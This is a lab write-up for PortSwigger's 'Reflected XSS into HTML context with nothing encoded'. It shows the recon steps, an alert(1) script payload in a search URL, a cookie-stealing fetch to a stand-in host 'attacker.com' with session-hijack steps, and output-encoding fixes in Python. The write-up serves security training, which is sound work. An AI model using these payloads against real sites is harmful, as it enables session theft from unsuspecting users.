# 03 — Reflected XSS in HTML Context with No Encoding

| | |
|---|---|
| **Platform** | PortSwigger Web Security Academy |
| **Lab** | Reflected XSS into HTML context with nothing encoded |
| **Category** | Cross-Site Scripting (XSS) — Reflected |
| **Difficulty** | 🟢 Apprentice |
| **OWASP** | A03:2021 — Injection |
| **Date** | May 2026 |

---

## What This Lab Teaches

Reflected XSS occurs when user-supplied input is immediately returned in the HTTP response without encoding — allowing an attacker to inject JavaScript that executes in the victim's browser. This is the simplest and most common form of XSS.

---

## Lab Overview

The application has a search function that reflects the search term back in the response:

```
GET /search?q=shoes
```

Response HTML:
```html
<p>You searched for: shoes</p>
```

The application does not encode or sanitise the input before reflecting it.

---

## Reconnaissance

1. Navigated to the search functionality
2. Entered a test string: `hello`
3. Observed `hello` reflected in the page source: `<p>You searched for: hello</p>`
4. Entered a single `<` character — it appeared unencoded in the source as `<`
5. This confirms the input is **reflected without HTML encoding** — XSS is possible

---

## Exploitation

### Payload
```javascript
<script>alert(1)</script>
```

### Request
```
GET /search?q=<script>alert(1)</script>
```

### Result
The browser renders the injected script tag and executes `alert(1)` — a popup appears confirming JavaScript execution in the page context.

Lab solved ✅

---

## Why This Is Dangerous

In a real attack scenario, the payload would not be `alert(1)`. An attacker would:

1. Craft a malicious URL with a payload that steals the victim's session cookie:
```javascript
<script>
  fetch('https://attacker.com/steal?c=' + document.cookie)
</script>
```

2. Send the link to a victim (via email, social media, chat)
3. When the victim clicks the link and the page loads, their session cookie is silently sent to the attacker
4. The attacker uses the stolen cookie to hijack the victim's session

---

## Key Takeaway

> **Always encode output.** Any user-supplied data rendered into HTML must be HTML-encoded — `<` becomes `&lt;`, `>` becomes `&gt;`. This prevents the browser from interpreting the input as HTML/JavaScript.

### Secure Code Pattern

❌ Vulnerable:
```python
return f"<p>You searched for: {user_input}</p>"
```

✅ Secure (Python):
```python
from html import escape
return f"<p>You searched for: {escape(user_input)}</p>"
```

---

## References
- [PortSwigger — Reflected XSS](https://portswigger.net/web-security/cross-site-scripting/reflected)
- [OWASP — XSS Prevention Cheat Sheet](https://cheatsheetseries.owasp.org/cheatsheets/Cross_Site_Scripting_Prevention_Cheat_Sheet.html)
